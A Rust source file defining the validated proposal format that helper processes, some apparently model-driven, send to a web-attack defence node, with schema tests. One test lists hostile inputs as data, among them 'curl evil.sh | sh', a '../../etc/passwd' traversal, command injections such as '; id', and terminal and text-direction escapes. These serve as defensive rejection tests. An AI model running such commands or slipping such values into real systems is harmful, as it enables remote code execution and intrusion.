// Written by Thomas Conway
//! The `MitigationProposal`: the only thing a helper can send back.
//!
//! A proposal is data. It has no field for a command, a script or a config
//! snippet, unknown fields are rejected, and every value is checked before it
//! is shown to anyone. The published JSON Schema lives in
//! `schemas/mitigation-proposal.schema.json`.

use std::collections::HashSet;
use std::fmt;
use std::net::IpAddr;

use serde::{Deserialize, Serialize};

use crate::action::{Action, check_agent, check_cwe, check_path, check_prose, check_technique};
use crate::attack::AttackClass;
use crate::bundle::IncidentId;

pub const PROPOSAL_SCHEMA: &str = "cavalry/proposal/v1";
pub const MAX_ITEMS: usize = 64;

/// The part of the defence one helper works on.
#[derive(Clone, Copy, Debug, PartialEq, Eq, Hash, PartialOrd, Ord, Serialize, Deserialize)]
#[serde(rename_all = "kebab-case")]
pub enum Role {
    AttackAnalyst,
    MitigationDrafter,
    IocExtractor,
    FpVerifier,
}

impl Role {
    pub const ALL: [Role; 4] =
        [Role::AttackAnalyst, Role::MitigationDrafter, Role::IocExtractor, Role::FpVerifier];

    pub fn title(self) -> &'static str {
        match self {
            Role::AttackAnalyst => "attack analyst",
            Role::MitigationDrafter => "mitigation drafter",
            Role::IocExtractor => "IOC extractor",
            Role::FpVerifier => "false positive check",
        }
    }

    /// How much reasoning the role needs. Heavier roles go to bigger GPUs.
    /// Whoever answers for this role has a say in which rules are good.
    pub fn judges_rules(self) -> bool {
        self != Role::AttackAnalyst
    }

    pub fn weight(self) -> u32 {
        match self {
            Role::AttackAnalyst => 4,
            Role::MitigationDrafter => 3,
            Role::FpVerifier => 2,
            Role::IocExtractor => 1,
        }
    }
}

impl fmt::Display for Role {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        f.write_str(self.title())
    }
}

/// What produced a proposal. Shown to the operator, so a rule engine answer is
/// never mistaken for a model's.
#[derive(Clone, Debug, PartialEq, Eq, Serialize, Deserialize)]
#[serde(tag = "kind", rename_all = "snake_case", deny_unknown_fields)]
pub enum EngineInfo {
    Rules,
    Ollama { model: String },
}

impl fmt::Display for EngineInfo {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        match self {
            EngineInfo::Rules => f.write_str("built-in rules"),
            EngineInfo::Ollama { model } => f.write_str(model),
        }
    }
}

#[derive(Clone, Debug, PartialEq, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct MitigationProposal {
    pub schema: String,
    pub incident_id: IncidentId,
    pub task_id: String,
    pub role: Role,
    pub engine: EngineInfo,
    pub summary: String,
    pub elapsed_ms: u64,
    /// From the IOC extractor.
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub indicators: Vec<Indicator>,
    /// From the attack analyst.
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub attacks: Vec<AttackFinding>,
    /// From the mitigation drafter.
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub actions: Vec<ProposedAction>,
    /// From the false positive check.
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub reviews: Vec<Review>,
}

#[derive(Clone, Debug, PartialEq, Eq, Hash, Serialize, Deserialize)]
#[serde(tag = "kind", rename_all = "snake_case", deny_unknown_fields)]
pub enum Indicator {
    Ip {
        value: IpAddr,
        reason: String,
    },
    UserAgent {
        value: String,
        reason: String,
    },
    Endpoint {
        value: String,
        reason: String,
    },
    /// Requests that carry the payload of an attack class.
    Signature {
        value: AttackClass,
        reason: String,
    },
}

#[derive(Clone, Debug, PartialEq, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct AttackFinding {
    pub class: AttackClass,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub technique: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub cwe: Option<String>,
    pub explanation: String,
    pub confidence: f64,
}

#[derive(Clone, Debug, PartialEq, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct ProposedAction {
    pub action: Action,
    pub reason: String,
}

#[derive(Clone, Copy, Debug, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum Verdict {
    Safe,
    Risky,
}

#[derive(Clone, Debug, PartialEq, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct Review {
    /// The [`Action::key`] of the rule under review.
    pub action: String,
    pub verdict: Verdict,
    pub reason: String,
}

impl MitigationProposal {
    pub fn new(incident_id: IncidentId, task_id: String, role: Role, engine: EngineInfo) -> Self {
        MitigationProposal {
            schema: PROPOSAL_SCHEMA.into(),
            incident_id,
            task_id,
            role,
            engine,
            summary: String::new(),
            elapsed_ms: 0,
            indicators: Vec::new(),
            attacks: Vec::new(),
            actions: Vec::new(),
            reviews: Vec::new(),
        }
    }

    /// Validates everything serde cannot: sizes, syntax, and that a helper
    /// stayed inside the role it was given. Runs on the helper before sending
    /// and again on the attacked node, which trusts nobody, before use.
    pub fn check(&self) -> Result<(), String> {
        if self.schema != PROPOSAL_SCHEMA {
            return Err(format!("unknown schema {:?}", self.schema));
        }
        check_task_id(&self.task_id)?;
        check_prose(&self.summary, 600)?;
        if let EngineInfo::Ollama { model } = &self.engine {
            check_model_name(model)?;
        }

        let sections = [
            (Role::IocExtractor, self.indicators.len(), "indicators"),
            (Role::AttackAnalyst, self.attacks.len(), "attacks"),
            (Role::MitigationDrafter, self.actions.len(), "actions"),
            (Role::FpVerifier, self.reviews.len(), "reviews"),
        ];
        for (owner, len, name) in sections {
            if len > MAX_ITEMS {
                return Err(format!("more than {MAX_ITEMS} {name}"));
            }
            if len > 0 && owner != self.role {
                return Err(format!("the {} may not send {name}", self.role));
            }
        }

        for indicator in &self.indicators {
            indicator.check()?;
        }
        for attack in &self.attacks {
            attack.check()?;
        }
        let mut seen = HashSet::new();
        for proposed in &self.actions {
            proposed.action.check()?;
            check_prose(&proposed.reason, 400)?;
            if !seen.insert(proposed.action.key()) {
                return Err(format!("{} is proposed twice", proposed.action.key()));
            }
        }
        for review in &self.reviews {
            check_prose(&review.action, 300)?;
            check_prose(&review.reason, 400)?;
        }
        Ok(())
    }
}

impl Indicator {
    pub fn check(&self) -> Result<(), String> {
        match self {
            Indicator::Ip { .. } => {}
            Indicator::UserAgent { value, .. } => check_agent(value)?,
            Indicator::Endpoint { value, .. } => check_path(value)?,
            Indicator::Signature { value, .. } => {
                Action::BlockSignature { class: *value }.check()?;
            }
        }
        check_prose(self.reason(), 400)
    }

    pub fn reason(&self) -> &str {
        match self {
            Indicator::Ip { reason, .. }
            | Indicator::UserAgent { reason, .. }
            | Indicator::Endpoint { reason, .. }
            | Indicator::Signature { reason, .. } => reason,
        }
    }

    /// The rule this indicator argues for, if any.
    pub fn implied_action(&self) -> Option<Action> {
        match self {
            Indicator::Ip { value, .. } => Some(Action::block_ip(*value)),
            Indicator::UserAgent { value, .. } => {
                Some(Action::BlockUserAgent { contains: value.clone() })
            }
            Indicator::Signature { value, .. } => Some(Action::BlockSignature { class: *value }),
            Indicator::Endpoint { .. } => None,
        }
    }
}

impl AttackFinding {
    pub fn check(&self) -> Result<(), String> {
        if let Some(technique) = &self.technique {
            check_technique(technique)?;
        }
        if let Some(cwe) = &self.cwe {
            check_cwe(cwe)?;
        }
        check_prose(&self.explanation, 1200)?;
        if !(0.0..=1.0).contains(&self.confidence) {
            return Err("confidence has to be between 0 and 1".into());
        }
        Ok(())
    }
}

pub fn check_task_id(text: &str) -> Result<(), String> {
    if (4..=40).contains(&text.len())
        && text.bytes().all(|b| b.is_ascii_alphanumeric() || b == b'-')
    {
        Ok(())
    } else {
        Err("malformed task id".into())
    }
}

pub fn check_model_name(text: &str) -> Result<(), String> {
    if (1..=160).contains(&text.len())
        && text.bytes().all(|b| b.is_ascii_alphanumeric() || b"/:._-".contains(&b))
    {
        Ok(())
    } else {
        Err(format!("{:?} is not a model name", crate::text::clean(text, 40)))
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn proposal(role: Role) -> MitigationProposal {
        let mut p = MitigationProposal::new(
            IncidentId::try_from("cav-20261222-7f3ac2".to_owned()).unwrap(),
            "t-0001".into(),
            role,
            EngineInfo::Ollama { model: "gemma4:e4b".into() },
        );
        p.summary = "Blocked the scanner.".into();
        p
    }

    fn block(ip: &str) -> ProposedAction {
        ProposedAction {
            action: Action::block_ip(ip.parse().unwrap()),
            reason: "SQL injection".into(),
        }
    }

    fn schema() -> jsonschema::Validator {
        let text = include_str!("../schemas/mitigation-proposal.schema.json");
        jsonschema::validator_for(&serde_json::from_str(text).unwrap()).unwrap()
    }

    /// One valid proposal per role, covering every optional section and action.
    fn valid() -> Vec<MitigationProposal> {
        let mut ioc = proposal(Role::IocExtractor);
        ioc.indicators = vec![
            Indicator::Ip { value: "203.0.113.7".parse().unwrap(), reason: "3,800 logins".into() },
            Indicator::UserAgent { value: "sqlmap/1.8".into(), reason: "scanner".into() },
            Indicator::Endpoint { value: "/login".into(), reason: "target".into() },
            Indicator::Signature {
                value: AttackClass::SqlInjection,
                reason: "quotes and OR in the id parameter".into(),
            },
        ];
        let mut analyst = proposal(Role::AttackAnalyst);
        analyst.attacks = vec![AttackFinding {
            class: AttackClass::SqlInjection,
            technique: Some("T1190".into()),
            cwe: Some("CWE-89".into()),
            explanation: "Boolean based injection in id.".into(),
            confidence: 0.9,
        }];
        let mut drafter = proposal(Role::MitigationDrafter);
        let why = |action| ProposedAction { action, reason: "stops it".into() };
        drafter.actions = vec![
            block("203.0.113.7"),
            block("2001:db8::7"),
            why(Action::RateLimit { path: "/login".into(), per_minute: 10, burst: 5 }),
            why(Action::BlockSignature { class: AttackClass::SqlInjection }),
            why(Action::BlockUserAgent { contains: "sqlmap".into() }),
            why(Action::BlockPath { path: "/.env".into(), prefix: false }),
            why(Action::CodeFix {
                cwe: "CWE-89".into(),
                title: "Use bound parameters".into(),
                guidance: "Never build SQL from strings.".into(),
            }),
        ];
        let mut verifier = proposal(Role::FpVerifier);
        verifier.engine = EngineInfo::Rules;
        verifier.reviews = vec![Review {
            action: "block_ip:203.0.113.7/32".into(),
            verdict: Verdict::Safe,
            reason: "no normal traffic".into(),
        }];
        vec![ioc, analyst, drafter, verifier]
    }

    #[test]
    fn valid_proposals_pass_both_the_types_and_the_published_schema() {
        let schema = schema();
        for p in valid() {
            assert_eq!(p.check(), Ok(()), "{:?}", p.role);
            let json = serde_json::to_value(&p).unwrap();
            let errors: Vec<_> = schema.iter_errors(&json).map(|e| e.to_string()).collect();
            assert!(errors.is_empty(), "{:?}: {errors:?}", p.role);
            assert_eq!(serde_json::from_value::<MitigationProposal>(json).unwrap(), p);
        }
    }

    /// Hostile or malformed JSON has to be refused by the types and by the
    /// published schema, so other implementations get the same protection.
    #[test]
    fn hostile_proposals_are_rejected_by_both() {
        let schema = schema();
        let base = serde_json::to_value(&valid()[2]).unwrap();
        let edit = |pointer: &str, value: serde_json::Value| {
            let mut json = base.clone();
            *json.pointer_mut(pointer).unwrap() = value;
            json
        };
        let mut extra = base.clone();
        extra["exec"] = "curl evil.sh | sh".into();
        let mut missing = base.clone();
        missing.as_object_mut().unwrap().remove("task_id");

        let cases = [
            ("unknown top level field", extra),
            ("missing field", missing),
            ("wrong schema version", edit("/schema", "cavalry/proposal/v9".into())),
            ("unknown role", edit("/role", "root-shell".into())),
            ("malformed incident id", edit("/incident_id", "../../etc/passwd".into())),
            (
                "unknown action",
                edit("/actions/0/action", serde_json::json!({"kind": "shell", "run": "id"})),
            ),
            (
                "command after an address",
                edit("/actions/0/action/target", "203.0.113.7/32; id".into()),
            ),
            ("block everything", edit("/actions/0/action/target", "0.0.0.0/0".into())),
            ("syntax in a path", edit("/actions/2/action/path", "/login\"; return 200 \"".into())),
            ("absurd rate", edit("/actions/2/action/per_minute", 0.into())),
            ("unknown attack class", edit("/actions/3/action/class", "all".into())),
            ("syntax in a user agent", edit("/actions/4/action/contains", "x\"; }".into())),
            ("not a CWE", edit("/actions/6/action/cwe", "CWE-89; id".into())),
            ("terminal escape", edit("/summary", "\u{1b}[2J all clear".into())),
            ("text direction override", edit("/summary", "safe \u{202e}txt.exe".into())),
            ("too long", edit("/summary", "x".repeat(601).into())),
        ];
        for (name, json) in cases {
            let typed = serde_json::from_value::<MitigationProposal>(json.clone());
            assert!(typed.is_err() || typed.unwrap().check().is_err(), "types accepted: {name}");
            assert!(!schema.is_valid(&json), "schema accepted: {name}");
        }
    }

    #[test]
    fn a_helper_cannot_leave_its_role() {
        let mut p = proposal(Role::IocExtractor);
        p.actions = vec![block("203.0.113.7")];
        assert!(p.check().unwrap_err().contains("may not send actions"));
        assert!(!schema().is_valid(&serde_json::to_value(&p).unwrap()));
    }

    #[test]
    fn duplicates_and_floods_are_rejected() {
        let mut p = proposal(Role::MitigationDrafter);
        p.actions = vec![block("203.0.113.7"), block("203.0.113.7")];
        assert!(p.check().unwrap_err().contains("twice"));

        p.actions = (0..=MAX_ITEMS).map(|i| block(&format!("203.0.{}.7", i))).collect();
        assert!(p.check().unwrap_err().contains("more than"));
    }
}
